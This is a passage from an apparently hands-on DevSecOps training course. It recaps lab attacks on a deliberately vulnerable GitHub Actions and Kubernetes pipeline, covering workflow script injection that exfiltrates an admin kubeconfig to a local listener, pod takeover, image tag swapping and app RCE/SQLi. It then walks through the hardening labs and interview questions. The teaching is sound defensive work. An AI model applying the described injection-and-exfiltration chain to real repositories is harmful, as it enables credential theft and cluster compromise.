| A4 app RCE + SQLi | A05:2025 Injection (Web Top 10) | the app is attack surface too; untrusted input in a shell or SQL = game over |

Keep the vulnerable workflow for now. In Part 3 you'll fix each hole and, in
Part 4, re-run these attacks to watch them fail or get caught.

## Part 2 recap — what you learned

Stop here before Part 3. You attacked your own pipeline four ways; this section
connects those attacks to how real breaches happen.

### What you did, lab by lab

| Lab | What you did | The weakness you used |
|---|---|---|
| Attacker box | Started a listener on `127.0.0.1:9000` that saves whatever it receives | Stands in for an attacker's server on the internet |
| 6 | Watched the injection happen locally, with a fake secret | An issue title pasted into a shell command |
| 7 | Added the "ChatOps" workflow `90-chatops-vulnerable.yml` | Untrusted input + a secret in the same job |
| 8 | **A1:** opened an issue whose title stole the admin kubeconfig | Script injection on a self-hosted runner |
| 9 | **A2:** used the stolen kubeconfig against the pod and namespace | Root container, writable filesystem, over-privileged token |
| 10 | **A3:** pushed a backdoored image over `:dev` | Mutable tag + an open registry |
| 10b | **A4:** RCE and SQL injection through the app, using only `curl` | Debug endpoint with `shell=True`, SQL built from strings |

### How the attacks chain together

```mermaid
flowchart LR
  atk([Attacker]) -- "issue title = payload" --> wf[90-chatops workflow]
  wf -- "runs on" --> runner[Self-hosted runner]
  runner -- "injected curl sends<br/>KUBECONFIG_ADMIN" --> box[(Attacker box<br/>attack/loot/)]
  box -- "A2: stolen kubeconfig" --> pod[kubenotes pod<br/>root, writable FS, SA token]
  pod -- "SA token: * on *" --> ns[Read Secrets,<br/>launch rogue pod]
  atk -- "A3: push backdoor<br/>over :dev" --> reg[(Registry)]
  reg -- "restart pulls<br/>attacker image" --> pod
  atk -- "A4: curl /admin/diag<br/>and /api/search" --> pod
```

One untrusted string (an issue title) turned into **full control of the
cluster**. A2 and A4 show that once an attacker reaches a weak pod, everything
that pod can do, they can do. A3 shows that whoever controls a mutable tag
controls production, without touching git.

### This lab vs real-world attacks

These are not textbook attacks. Each one has happened to real organisations:

| Lab attack | The real-world version | Real incident |
|---|---|---|
| **A1** script injection in a workflow | Untrusted text (issue/PR titles, branch names, commit messages) interpolated into `run:` | **Ultralytics, Dec 2024:** a crafted branch name injected into a GitHub Actions workflow led to cryptominer code in published PyPI releases |
| **A1** stealing CI secrets | Exfiltrating tokens and keys from a CI environment | **Codecov, 2021:** a modified CI uploader script sent customers' CI environment variables (secrets) to an attacker for about two months |
| **A1** moving tags on actions | A tag like `@v5` silently pointed at malicious code | **tj-actions/changed-files, Mar 2025 (CVE-2025-30066):** tags were repointed to code that dumped secrets into public build logs |
| **A2** abusing a weak workload | Root containers, mounted tokens, broad RBAC | **Tesla, 2018:** an exposed Kubernetes console with cloud credentials was used to run cryptominers |
| **A3** swapping an image | Tampering with what gets deployed, outside code review | The reason supply-chain frameworks (SLSA) and image signing exist |
| **A4** RCE + SQL injection | OWASP Top 10 **A05:2025 Injection**: input reaches a shell or a query | One of the most common web vulnerabilities, year after year |

| In this lab | In the real world |
|---|---|
| Attacker box on `127.0.0.1:9000` | A server anywhere on the internet; the runner usually has outbound access to it |
| You open the malicious issue | Anyone can open an issue or a PR on a **public** repo |
| `attack/loot/` | Stolen keys are used within minutes, often by automated bots |
| One kind cluster | Production clusters, cloud accounts and customer data |

### Commands you used in Part 2

| Command | What it does |
|---|---|
| `attack/attacker-box.sh start` / `stop` / `tail` | Start, stop and watch the fake attacker server |
| `attack/a1-pipeline-injection/prove-injection-locally.sh` | Show the injection with a fake secret, no GitHub needed |
| `attack/a1-pipeline-injection/exploit.sh` | Open the malicious issue (A1) |
| `attack/a2-pod-compromise/exploit.sh <kubeconfig> dev` | Take over the pod and namespace (A2) |
| `attack/a3-image-tampering/exploit.sh dev` | Replace the running image (A3) |
| `attack/a4-app-injection/arm.sh` / `exploit.sh` | Plant the vulnerable routes, then attack them (A4) |
| `attack/reset.sh` | Remove the rogue pod, markers and loot |

### Check yourself

You're ready for Part 3 if you can answer these without looking:

1. In A1, what exactly turns an issue title into a command?
2. Why does A1 hurt so much more on a *self-hosted* runner?
3. Name the three weaknesses in the Part 1 pod that A2 relies on.
4. In A3, why didn't anyone notice the image was replaced?
5. How is A4 different from A1–A3, and why does it matter?
6. Which single Part 1 secret, if it had not existed, would have made A1 almost harmless?

<details>
<summary><b>Show answers</b> (try first, then check)</summary>

**1. What turns an issue title into a command?**
The workflow puts `${{ github.event.issue.title }}` directly inside a `run:`
script. GitHub pastes the text in **before** the shell runs, so the shell sees
it as code. The payload's `";` closes the workflow's `echo` and starts the
attacker's own command. This is **script injection** (OWASP CICD-SEC-4).

**2. Why is it worse on a self-hosted runner?**
The injected command runs on *your* machine, inside your network, next to your
cluster and files, with the job's secrets in its environment. A self-hosted
runner that isn't wiped after each job can also keep anything the attacker
leaves behind.

**3. The three weaknesses A2 relies on?**
The container runs as **root**, its root **filesystem is writable**, and a
**ServiceAccount token** with `*` on `*` in the namespace is mounted into the
pod. Root + writable FS let the attacker drop tools; the token lets them read
Secrets and start a rogue pod.

**4. Why did nobody notice the A3 image swap?**
The Deployment still says `kubenotes:dev`. Only the image *behind* the tag
changed, so git, the YAML and the pipeline all look identical. Nothing checks
*which* image (digest) runs or *who built it* (signature).

**5. How is A4 different?**
A1–A3 attack the CI/CD system. A4 attacks the **running application** over
plain HTTP, with no credentials at all, through injection into a shell and a
SQL query (OWASP A05:2025 Injection). Securing the pipeline isn't enough: the app is attack
surface too.

**6. Which secret made A1 so damaging?**
`KUBECONFIG_ADMIN`: a long-lived, cluster-admin credential stored as a repo
secret. Without it, the injection still runs code, but there is no master key
to steal. Part 3 removes it with OIDC (Lab 12).

</details>

### Interview questions — Part 2

Security interviews love these, because you can only answer them well if you've
seen the attack happen. Answer out loud, then open the model answer.

#### Fundamentals

**1. What is script injection in GitHub Actions, and how do you prevent it?**

<details><summary>Model answer</summary>

It happens when untrusted event data (issue/PR titles, bodies, branch names,
commit messages) is put into a `run:` script with `${{ … }}`. GitHub expands
the expression before the shell runs, so the text becomes code. **Prevention:**
pass the value through an environment variable (`env: TITLE: ${{ … }}`, then
use `"$TITLE"` in the script), so the shell treats it as data; or use an action
that takes it as an input. Lint for it with actionlint and zizmor (Part 3).
</details>

**2. What is the OWASP Top 10 CI/CD Security Risks list? Name a few.**

<details><summary>Model answer</summary>

A list of the most common ways CI/CD systems get attacked. Examples:
**CICD-SEC-4 Poisoned Pipeline Execution** (running attacker-controlled code
in the pipeline, as in A1), **CICD-SEC-5 Insufficient PBAC** (pipeline jobs
with too much access), **CICD-SEC-6 Insufficient credential hygiene**
(long-lived, over-privileged secrets, like `KUBECONFIG_ADMIN`), and
**CICD-SEC-3 Dependency chain abuse**.
</details>

**3. What is a Kubernetes ServiceAccount token, and why is mounting it by default risky?**

<details><summary>Model answer</summary>

It's the identity a pod uses to call the Kubernetes API. By default it's
mounted at `/var/run/secrets/kubernetes.io/serviceaccount/token`. If the app
doesn't need the API, the token is pure risk: anyone who gets code execution
in the pod (A2, A4) inherits its permissions. Set
`automountServiceAccountToken: false` and give each app its own ServiceAccount
with minimal RBAC.
</details>

**4. What are SQL injection and command injection? How do you fix them in code?**

<details><summary>Model answer</summary>

Both happen when user input is joined into something that gets *interpreted*:
a SQL query or a shell command. **Fix SQL injection** with parameterised
queries (`cursor.execute("... WHERE title LIKE ?", (q,))`), never string
formatting. **Fix command injection** by not using a shell at all: call the
program with an argument list (`subprocess.run(["ping", "-c1", host])`, no
`shell=True`), validate input against an allow-list, or remove the feature.
SAST tools (Semgrep, Bandit) flag both patterns.
</details>

#### Applied

**5. A self-hosted runner is attached to a public repository. What's the risk?**

<details><summary>Model answer</summary>

Anyone can fork a public repo and open a pull request. If workflows run on
pull requests from forks, a stranger's code runs on your runner, inside your
network. GitHub recommends never using self-hosted runners with public repos.
If you must, require approval for outside contributors, use ephemeral runners
(destroyed after one job) in an isolated network, and never expose secrets to
fork-triggered workflows.
</details>

**6. What's the difference between `pull_request` and `pull_request_target`, and why is the second one dangerous?**

<details><summary>Model answer</summary>

`pull_request` runs with the PR's code but **no secrets** and a read-only token
for forks. `pull_request_target` runs in the context of the **base** repo, with
**secrets and a write token**. If such a workflow checks out and runs the PR's
code (or interpolates its titles/branch names), an attacker's code runs with
your secrets. Several real incidents, including Ultralytics in 2024, started
this way.
</details>

**7. Your CI secrets may have leaked. What do you do, in order?**

<details><summary>Model answer</summary>

1) **Revoke and rotate** every exposed credential first (assume it's already
used). 2) **Contain:** disable the affected workflow or runner, block the
attacker's access paths. 3) **Investigate** with logs: CI run logs, the
Kubernetes audit log, cloud audit trails (e.g. CloudTrail) for what the
credential was used for. 4) **Remove persistence** the attacker may have left
(rogue pods, new users/keys, RBAC changes). 5) **Fix the root cause** (here:
the injection and the long-lived secret). 6) Write a blameless post-mortem.
</details>

**8. Why is deploying by tag a supply-chain risk?**

<details><summary>Model answer</summary>

A tag is just a pointer that anyone with registry push access can move (A3).
The cluster pulls whatever the tag points at *now*, which may not be what was
built, tested and reviewed. Deploy by **digest**, and verify a **signature**
proving the image came from your pipeline, so a swapped image is refused.
</details>

#### Design and senior-level

**9. How would you threat-model a CI/CD pipeline?**

<details><summary>Model answer</summary>

Map every component and trust boundary: source repo, triggers, runners,
secrets, third-party actions, artifact registry, deploy credentials, and the
cluster. For each, ask what an attacker controls (inputs like issue titles,
PRs from forks, dependencies, tags) and what they can reach from there (STRIDE
works well). Look for chains like A1→A2: untrusted input → code execution on
the runner → stolen credential → cluster. Then prioritise the controls that
break the most chains: least privilege, no long-lived secrets, isolated
ephemeral runners, signed artifacts, admission policy.
</details>

**10. Explain "blast radius" using what you saw in Part 2.**

<details><summary>Model answer</summary>

Blast radius is how much damage one compromised piece can do. In Part 2, one
issue title reached a **cluster-admin** credential, so the blast radius was the
whole cluster. Every control in Part 3 shrinks it: OIDC tokens that last
minutes and only work in one namespace, a pod with no token and no root, admission
policies that refuse rogue pods. Good security assumes something *will* be
compromised and limits how far it spreads.
</details>

**11. What is defence in depth? Use A4 as an example.**

<details><summary>Model answer</summary>

Several independent layers, so one failure isn't fatal. For A4: SAST catches
the injection before it ships; the code uses parameterised queries and no
shell; and even if an RCE still slips through, the hardened pod runs as
non-root with a read-only filesystem and **no token to steal**, so the attacker
gains very little. Detection (Part 4) then catches the attempt.
</details>

**12. How do supply-chain attacks on CI differ from attacks on the application?**

<details><summary>Model answer</summary>

Application attacks (A4) target the running service and its data. Supply-chain
attacks (A1, A3, tj-actions, Codecov) target **how software is built and
delivered**, so the attacker's code ships *inside* your trusted product, signed
and deployed by your own pipeline, and often reaches many downstream users at
once. Defences include pinned and reviewed dependencies, least-privilege and
isolated builds, provenance and signatures (SLSA, cosign), and verifying at
deploy time.
</details>

### References for Part 2

- [OWASP Top 10 CI/CD Security Risks](https://owasp.org/www-project-top-10-ci-cd-security-risks/)
- [GitHub Actions: script injections](https://docs.github.com/en/actions/concepts/security/script-injections)
- [GitHub Security Lab: untrusted input in workflows](https://securitylab.github.com/resources/github-actions-untrusted-input/)
- [OWASP Top 10 (web apps)](https://owasp.org/Top10/)
- [Kubernetes RBAC](https://kubernetes.io/docs/reference/access-authn-authz/rbac/)
- [Kubernetes service accounts](https://kubernetes.io/docs/concepts/security/service-accounts/)
- [MITRE ATT&CK: Containers matrix](https://attack.mitre.org/matrices/enterprise/containers/)

**Next:** [Part 3 — Make it a DevSecOps pipeline →](#part-3--make-it-a-devsecops-pipeline) · [↑ Contents](#contents)


---

# Part 3 — Make it a DevSecOps pipeline

Now close every door Part 2 walked through. **Each lab is one control**, and
each control maps to an attack you just ran — after each one, re-run the
matching attack and watch it fail.

Everything here is a `make` target that runs the **same** containerised
scanner locally and in CI, so "green on my laptop" means "green in the
pipeline".

> **The tools you'll meet in this part** (all run as containers — nothing to
> install except cosign):
>
> | Tool | Kind of check | What it looks at |
> |---|---|---|
> | **Gitleaks** | secrets | passwords/keys anywhere in git history |
> | **Semgrep / Bandit** | SAST (static code) | insecure code patterns |
> | **Trivy** | SCA + image + config | known CVEs in deps & image, misconfig |
> | **Hadolint** | lint | Dockerfile mistakes |
> | **Conftest / OPA** | policy | your own rules on the manifests |
> | **Gatekeeper** | admission | blocks bad resources *at* the cluster |
> | **Kubescape** | benchmark | manifests vs NSA-CISA + MITRE |
> | **kube-bench** | benchmark | the cluster vs the CIS Benchmark |
> | **cosign** | signing | proves an image came from your pipeline |
> | **OWASP ZAP** | DAST (dynamic) | the *running* app over HTTP |
>
> "Shift-left" means running a check early (on your laptop / in CI) instead of
> waiting for something to go wrong in production.

---

## Lab 11 — Harden the workload  *(closes A2)*

**What you're doing:** switching from the insecure Part 1 deployment to the
hardened one, and re-running the A2 attack to watch it fail.

Compare `k8s/insecure/deployment.yaml` with `k8s/base/deployment.yaml`. The
hardened one: runs as a fixed non-root user, read-only root filesystem, drops
**all** capabilities, no privilege escalation, a seccomp profile, resource
limits, probes, a NetworkPolicy, and — crucially — `automountServiceAccount
Token: false`, so there is **no token in the pod** for an attacker to steal.

```bash
make deploy ENV=dev            # now deploys k8s/overlays/dev (the hardened set)
# re-run A2 against it:
attack/a2-pod-compromise/exploit.sh ~/.kube/config dev
```

`make deploy` deploys the app **by digest** (the exact image fingerprint, not a
movable tag). If the image for your current commit isn't built yet, it builds
and pushes it first, so this works on its own.

A2 now stalls: `id` shows a non-root user, there is no SA token to read, the
root filesystem is read-only. **Defence in depth** — several small limits, each
removing one of the attacker's moves.

---

## Lab 12 — Replace the stolen-able kubeconfig with OIDC federation  *(closes A1's prize)*

**What you're doing:** removing the thing A1 stole. **OIDC federation** means the
cluster trusts GitHub's identity provider directly, so your pipeline proves who
it is with a **short-lived token** instead of a stored admin kubeconfig.

```bash
make oidc             # trusts GitHub OIDC from THIS repo automatically
```

Read what it did (`platform/oidc.sh`, `platform/auth/auth-config.yaml.tpl`):
the API server now validates a GitHub-signed JWT (a signed token), checks it was
minted for this cluster, that it comes from **your** repo on **main** bound to
the **dev** or **prod** environment, and maps it to a Kubernetes user with a
**least-privilege** Role (`platform/rbac/ci-deployer.yaml.tpl`) in that one
namespace. A `dev` token cannot touch `prod`.

Publish the (public, non-secret) connection details as repo variables so the
pipeline can find the cluster:

```bash
make oidc-vars           # sets KIND_API_SERVER, KIND_AUDIENCE, KIND_CA_DATA
```

There is now **no cluster credential to steal** — tokens live for minutes and
only work from your pipeline. Delete the old secret:

```bash
gh secret delete KUBECONFIG_ADMIN
```

> **Heads-up:** the Part 1 pipeline (`10-ci-insecure.yml`) still reads that
> secret, so any push between now and Lab 14 goes **red at the deploy step**.
> That's expected — Lab 14 replaces it with the OIDC-based `20-ci.yml`/`21-cd.yml`.

---

## Lab 13 — Remove the injection, fix the input handling  *(closes A1)*

**What you're doing:** deleting the vulnerable ChatOps workflow. The fixed
pipeline never needs a pattern like it.

```bash
git rm .github/workflows/90-chatops-vulnerable.yml
git commit -m "remove vulnerable chatops bot"
```

The rule it broke: **never interpolate untrusted input (`${{ github.event.*
}}`) into a shell**. Pass it through `env:` instead, where the shell treats it
as data, not code. The secure workflows waiting in `ci/workflows/20-ci.yml` and
`21-cd.yml` do exactly this.

---

## Lab 14 — Turn on the scans and secure the pipeline itself

**What you're doing:** running every static security gate on your laptop, then
replacing the insecure pipeline with the secure one that runs those same gates
on every push.

```bash
make scan            # gitleaks (secrets) + semgrep/bandit (SAST) + trivy (SCA) + hadolint/trivy/conftest (IaC & policy)
make policy-test     # unit tests for the OPA policies
make scan-workflows  # actionlint + zizmor on the workflows themselves
```

What you're seeing: `make scan` runs four kinds of check in order — **secrets**
(Gitleaks), **code** (Semgrep/Bandit), **dependencies** (Trivy), and
**manifests/Dockerfile** (Hadolint/Trivy/Conftest). On the hardened code they
all pass. `scan-workflows` checks the workflow files themselves and flags the
**insecure** Part 1 pipeline (unpinned actions, over-broad token).

> **See SAST earn its keep.** If you armed the Part 2 app attack (Lab 10b) and
> left `app/insecure_demo.py` in place, `make scan-sast` **fails** — Semgrep and
> Bandit flag the `shell=True` command injection and the raw-SQL query. That is
> shift-left working: the A4 RCE/SQLi is caught on your laptop, before it ships.
> The fix is to delete the debug route (`rm -f app/insecure_demo.py`); the
> parameterised query in `app.py` already handles safe search.

Now replace the insecure pipeline. The secure `20-ci.yml` runs all these gates
on every push and PR, and `21-cd.yml` deploys over OIDC by digest:

```bash
git rm .github/workflows/10-ci-insecure.yml
cp ci/workflows/20-ci.yml ci/workflows/21-cd.yml .github/workflows/
git add .github/workflows/
git commit -m "secure CI/CD: scans + OIDC deploy"
git push
sleep 5 && gh run watch      # give GitHub a few seconds to start the run
```

Notice the secure workflows **pin actions to a commit SHA**, use a
**read-only** default token, request `id-token: write` only where needed, and
set `persist-credentials: false`.

---

## Lab 15 — Enforce Pod Security  *(closes A2 for any pod)*

**What you're doing:** telling the cluster to refuse insecure pods *at
admission* — before they ever run — using Kubernetes' built-in **Pod Security**
standard, cluster-wide.

```bash
platform/psa-restricted.sh                                       # labels dev/prod "restricted"
kubectl --context kind-devsecops -n dev apply -f k8s/insecure/   # pods now refused
kubectl --context kind-devsecops -n dev get events --field-selector reason=FailedCreate
```

The second command tries to apply the insecure Part 1 manifest again. Pod
Security checks **pods**, not Deployments, so the `apply` itself succeeds with a
**warning** listing exactly what's wrong (`runAsNonRoot`,
`allowPrivilegeEscalation`, capabilities, seccomp) — and then every pod the
Deployment tries to create is **refused** (`FailedCreate` events). A bare pod
(like A2's `rogue-miner`) is rejected outright with `Forbidden`. The pod no
longer fits — which is the point. Put the app back with `make deploy ENV=dev`
(the hardened deployment runs fine).

---

## Lab 16 — Admission policy with OPA Gatekeeper  *(closes A2 rogue pods, A3)*

**What you're doing:** adding **Gatekeeper**, a policy engine that inspects every
resource as it's created and denies the ones that break your rules. Pod Security
covers the pod; Gatekeeper covers everything else — where images may come from,
no `:latest`, required limits, and (in prod) **digests only**, so nobody can
`kubectl set image ...:hotfix` around the pipeline (A3).

```bash
make gatekeeper
# try the hand-made "hotfixes" Gatekeeper should refuse:
kubectl --context kind-devsecops -n dev  apply -f platform/gatekeeper/examples/sneaky-pod.yaml
kubectl --context kind-devsecops -n prod apply -f platform/gatekeeper/examples/hotfix-by-tag.yaml
```

Both are **denied**, with the policy id in the message — e.g. `[only-local-registry]`,
`[no-latest-tag]`, `[require-limits]` for the sneaky pod, and `[prod-digest-only]`
for the tag hotfix. The same rules run **shift-left** in CI via `conftest`
(`make scan-iac`), so a bad manifest fails the PR long before admission.

---

## Lab 16b — Measure against the standards: Kubescape + CIS benchmark

**What you're doing:** Conftest and Gatekeeper enforce **your** rules. Now you
measure against **industry standards** — the gap you can't see is the one that
gets you. A *benchmark* scores you against a published security standard.

**Kubescape — scan the manifests (shift-left, no cluster):**

```bash
make scan-config        # k8s/base against the NSA-CISA + MITRE frameworks
```

The hardened base passes. Now watch the insecure Part 1 manifest fail the same
frameworks:

```bash
docker run --rm -v "$PWD:/src" -w /src quay.io/kubescape/kubescape-cli:v4.0.21 \
  scan framework nsa,mitre k8s/insecure --format pretty-printer
```

This is what Kubescape adds over conftest: findings mapped to **NSA-CISA**
hardening guidance and **MITRE ATT&CK** techniques, not just pass/fail. It runs
in CI (`20-ci.yml`), so a weak manifest fails the PR.

**kube-bench — benchmark the running cluster (CIS):**

```bash
make cis                # runs kube-bench as a Job against the kind node
```

You'll see `[PASS]`, `[WARN]` and `[FAIL]` lines against the **CIS Kubernetes
Benchmark** (and a summary like "65 checks PASS, 11 FAIL, 55 WARN"). kind is a
developer cluster, not a hardened distribution, so there are real FAILs — that
is the lesson. A benchmark measures the distance between what you run and the
standard. Read `reports/kube-bench.txt` and pick three findings you'd fix on a
production cluster.

---

## Lab 17 — Sign and verify images  *(closes A3)*

**What you're doing:** making images tamper-evident. **cosign** cryptographically
**signs** each image, tying it to your repo's GitHub identity; the deploy step
**verifies** that signature first. An unsigned or foreign image (like A3's
backdoor) fails verification and never reaches the cluster.

CI signs by digest (`ci/sign.sh`) and CD verifies before deploying
(`ci/verify.sh`). "Keyless" means there's no private key to manage — cosign uses
a short-lived certificate tied to the workflow's identity. Locally you can just
confirm the tool is present (real signing needs the pipeline + internet):

```bash
# (runs in CI; to try locally you need cosign + internet for Fulcio/Rekor)
cosign version
```

Note where the check lives: the signature is verified by the **CD pipeline**
before it deploys. The cluster itself does not check signatures — Gatekeeper's
`prod-digest-only` rule only demands a digest. Real platforms add admission-time
verification (Sigstore policy-controller or Kyverno `verifyImages`) so a
hand-applied unsigned image is refused too.

---

## Lab 17b — Dynamic scan the running app (DAST)

**What you're doing:** scanning the *running* app from the outside. Every scan so
far was **static** (it read code, manifests, the image). **DAST** (Dynamic
Application Security Testing) is different: **OWASP ZAP** drives the live app
over HTTP, like an attacker with no source access, and reports what it finds
(missing security headers, exposed endpoints, injection responses).

```bash
make build push
make deploy ENV=dev          # hardened, deploy-by-digest
make dast ENV=dev            # OWASP ZAP baseline against the app in dev
```

ZAP crawls the service in the cluster and writes `reports/zap-report.html`
(open it in a browser). It takes a few minutes. Because Part 3 hardened the app
(security headers, locked-down responses), the baseline comes back **clean** —
compare that to running it against the Part 1 app. DAST is the complement to
SAST: static scanning proves the code *looks* right, DAST proves the deployed
app *behaves* right.

> Static (SAST/SCA/IaC/config) → build → sign → admission → **DAST on the live
> app** → detection. Each layer sees something the others can't.

---

### What you built: security-first architecture

| Attack (Part 2) | Control (Part 3) | Lab |
|-----------------|------------------|-----|
| A1 injection | env-pass input, pinned actions, least-priv token | 13, 14 |
| A1 stolen kubeconfig | OIDC federation, short-lived scoped tokens | 12 |
| A2 pod takeover | non-root, read-only FS, no SA token, tight RBAC | 11 |
| A2 any insecure pod | Pod Security `restricted` | 15 |
| A2 bad deploy by hand | Gatekeeper admission + conftest shift-left | 16 |
| A3 image swap | deploy by digest, cosign sign + verify | 16, 17 |
| A4 app RCE + SQLi | SAST catches it (14), no debug route, no token in pod (11) | 11, 14 |
| gap vs. standards | Kubescape (NSA/MITRE) + kube-bench (CIS Benchmark) | 16b |
| vulnerable running app | OWASP ZAP dynamic scan (DAST) | 17b |

## Part 3 recap — what you learned

Stop here before Part 4. You turned a plain pipeline into a DevSecOps pipeline:
security checks at every stage, from the first commit to the running pod.

### What you did, lab by lab

| Lab | Control you added | Attack it stops |
|---|---|---|
| 11 | Hardened workload: non-root, read-only FS, no SA token, limits, NetworkPolicy, deploy by digest | A2, and limits A4 |
| 12 | **OIDC federation**: short-lived, per-environment tokens instead of `KUBECONFIG_ADMIN` | A1's prize (nothing left to steal) |
| 13 | Removed the injectable workflow; untrusted input goes through `env:` | A1 |
| 14 | Scans (secrets, SAST, SCA, IaC/policy, workflow lint) + the secure `20-ci` / `21-cd` pipelines | A1, A4, and much more |
| 15 | Pod Security `restricted` on `dev` and `prod` | A2 for *any* pod |
| 16 | OPA **Gatekeeper** admission policies (+ the same rules in CI with conftest) | A2 rogue pods, A3 tag hotfixes |
| 16b | Benchmarks: **Kubescape** (NSA-CISA, MITRE) and **kube-bench** (CIS) | Gaps you didn't know you had |
| 17 | **cosign** keyless signing in CI, verification in CD | A3 |
| 17b | **OWASP ZAP** DAST against the running app | Runtime web flaws |

### The secure pipeline you built

```mermaid
flowchart LR
  push[Push or PR] --> scans

  subgraph ci["20-ci.yml (secure CI)"]
    scans["make scan<br/>Gitleaks · Semgrep/Bandit ·<br/>Trivy SCA · Hadolint/Trivy/Conftest"]
    wf["make scan-workflows<br/>actionlint · zizmor"]
    kscape["make scan-config<br/>Kubescape"]
    build["Build + push image,<br/>Trivy image scan, SBOM"]
    sign["cosign sign<br/>(keyless, by digest)"]
    scans --> wf --> kscape --> build --> sign
  end

  subgraph cd["21-cd.yml (secure CD)"]
    verify["cosign verify"]
    oidc["OIDC token<br/>(minutes, one namespace)"]
    deploy["Deploy by digest"]
    verify --> oidc --> deploy
  end

  sign -- "CI succeeded on main" --> verify

  subgraph cluster["kind cluster"]
    adm["Admission:<br/>Pod Security restricted<br/>+ Gatekeeper"]
    pod["Hardened pod<br/>non-root · read-only · no token"]
    adm --> pod
  end

  deploy --> adm
  pod -. "make dast (ZAP)" .-> zap[DAST report]
```

**Shift left, then enforce:** most problems are caught on your laptop or in the
PR (`make scan`, conftest, Kubescape). Whatever slips through is refused at the
cluster door (Pod Security, Gatekeeper). The CD pipeline verifies each image's
signature before it deploys. And the running app is still tested from the
outside (ZAP).

### Every attack, and what stops it now

| Attack (Part 2) | Stopped by | Lab |
|---|---|---|
| A1 injection | `env:` instead of `${{ }}` in shell, pinned actions, read-only token, `scan-workflows` | 13, 14 |
| A1 stolen kubeconfig | OIDC: nothing long-lived to steal; tokens last minutes and only work in one namespace | 12 |
| A2 pod takeover | Non-root, read-only FS, no SA token, tight RBAC | 11 |
| A2 any insecure pod | Pod Security `restricted` | 15 |
| A2 rogue pod / bad manifest | Gatekeeper + conftest | 16 |
| A3 image swap | Deploy by digest, cosign verify, Gatekeeper `prod-digest-only` | 16, 17 |
| A4 RCE + SQLi | SAST in CI, parameterised SQL, no debug route, no token in the pod | 11, 14 |

### This lab vs a real company

| In this lab | In a real company | Examples |
|---|---|---|
| OIDC trust configured on the kind API server | Cloud IAM trusts GitHub's OIDC provider | AWS IAM role + `aws-actions/configure-aws-credentials`, Azure workload identity federation, GCP Workload Identity Federation |
| Gitleaks, Semgrep/Bandit, Trivy as containers | The same tools, or a platform | GitHub Advanced Security (CodeQL, secret scanning, Dependabot), Snyk, SonarQube, Wiz, Prisma Cloud |
| Gatekeeper policies | Gatekeeper or **Kyverno**, managed centrally | Policy libraries per cluster, exceptions tracked |
| Pod Security `restricted` labels | The same built-in standard, set on every namespace | Plus cloud guardrails (AWS SCPs, Azure Policy) |
| cosign keyless signing + `ci/verify.sh` | Signature verification **in the cluster** at admission | Sigstore policy-controller, Kyverno `verifyImages`, AWS Signer, Notation |
| `environment: prod` in `21-cd.yml` | Required reviewers + protected branches before prod | GitHub Environments, change management |
| kube-bench on kind | CIS checks on managed clusters | EKS/AKS/GKE security posture tools, Kubescape operator |
| ZAP baseline on demand | DAST on every release or nightly | OWASP ZAP in CI, Burp Suite Enterprise, StackHawk |

### Commands you used in Part 3

| Command | What it does |
|---|---|
| `make deploy ENV=dev` | Deploy the hardened manifests by digest |
| `make oidc` / `make oidc-vars` | Trust GitHub OIDC for this repo / publish cluster details as repo variables |
| `gh secret delete KUBECONFIG_ADMIN` | Remove the stealable credential |
| `make scan` | Secrets + SAST + SCA + IaC/policy |
| `make scan-sast` / `scan-deps` / `scan-iac` / `scan-secrets` | Run one scan family on its own |
| `make policy-test` | Unit-test the Rego policies |
| `make scan-workflows` | actionlint + zizmor on `.github/workflows` |
| `make scan-image` / `make sbom` | Trivy image scan / CycloneDX SBOM |
| `platform/psa-restricted.sh` | Enforce Pod Security `restricted` on `dev` and `prod` |
| `make gatekeeper` | Install Gatekeeper and the policies |
| `make scan-config` / `make cis` | Kubescape on manifests / kube-bench on the cluster |
| `make dast ENV=dev` | OWASP ZAP baseline against the running app |

### Check yourself

You're ready for Part 4 if you can answer these without looking:

1. Why is OIDC safer than storing a kubeconfig, even a least-privilege one?
2. What's the difference between Pod Security and Gatekeeper? Why use both?
3. SAST, SCA, IaC scanning and DAST: what does each one look at?
4. What does cosign keyless signing prove, and where is it checked?
5. Why run the same rules in CI (conftest) *and* at admission (Gatekeeper)?
6. kube-bench still shows FAILs on kind. Is the lab broken?

<details>
<summary><b>Show answers</b> (try first, then check)</summary>

**1. Why is OIDC safer than a stored kubeconfig?**
There's **nothing stored to steal**. Each run gets a GitHub-signed token that
lasts minutes, and the cluster only accepts it from *your* repo, on `main`, for
the right **environment**, mapping it to a Role in **one** namespace. A stolen
token expires almost immediately and can't touch `prod` from `dev`. A stored
kubeconfig works anywhere, for anyone, until someone remembers to rotate it.

**2. Pod Security vs Gatekeeper?**
**Pod Security** is built into Kubernetes and checks one thing: how securely a
*pod* is configured (non-root, no privilege escalation, capabilities,
seccomp). **Gatekeeper** checks *any* resource against *your own* rules (only
our registry, no `:latest`, limits required, digests only in prod). Pod
Security is the quick, standard baseline; Gatekeeper covers everything else.

**3. What does each scan type look at?**
**SAST** reads your source code for insecure patterns (Semgrep, Bandit).
**SCA** checks your dependencies for known CVEs (Trivy). **IaC/config
scanning** checks the Dockerfile and Kubernetes manifests (Hadolint, Trivy,
Conftest, Kubescape). **DAST** attacks the *running* app over HTTP (ZAP).
Static scans see the code; DAST sees how it behaves when deployed.

**4. What does cosign keyless signing prove?**
That the image (by **digest**) was built and signed by **your repo's
workflow**: the signing certificate is tied to the workflow's GitHub identity,
and the signature is recorded in a public transparency log. The CD workflow
checks it with `ci/verify.sh` before deploying, so A3's backdoored image is
refused.

**5. Why the same rules in CI and at admission?**
**CI (shift left)** gives fast, friendly feedback: the PR fails before anything
ships. **Admission** is the enforcement point that can't be skipped: it also
catches changes made *outside* the pipeline, like a hand-typed `kubectl set
image` (A3). One is for developers, the other is the guarantee.

**6. Is the lab broken if kube-bench shows FAILs?**
No. kind is a developer cluster, not a hardened distribution, so some CIS
checks fail. That's the lesson: a benchmark measures the distance between what
you run and the standard. In production you fix or formally accept each
finding.

</details>

### Interview questions — Part 3

These are core DevSecOps interview topics. Answer out loud, then open the model
answer.

#### Fundamentals

**1. What does "shift left" mean in DevSecOps? Give examples from this course.**

<details><summary>Model answer</summary>

Running security checks as **early** as possible, where fixing is cheap: on the
laptop and in the PR, instead of in production. Examples: `make scan` before
pushing, conftest running the same rules as Gatekeeper in CI, actionlint and
zizmor on workflow files, Kubescape on manifests before they reach a cluster.
Shift left doesn't remove the need for enforcement at deploy time and
monitoring at runtime; it's the first layer, not the only one.
</details>

**2. Explain SAST, SCA, DAST and IaC scanning, with a tool for each.**

<details><summary>Model answer</summary>

**SAST** (static code analysis): finds insecure code patterns, e.g. Semgrep,
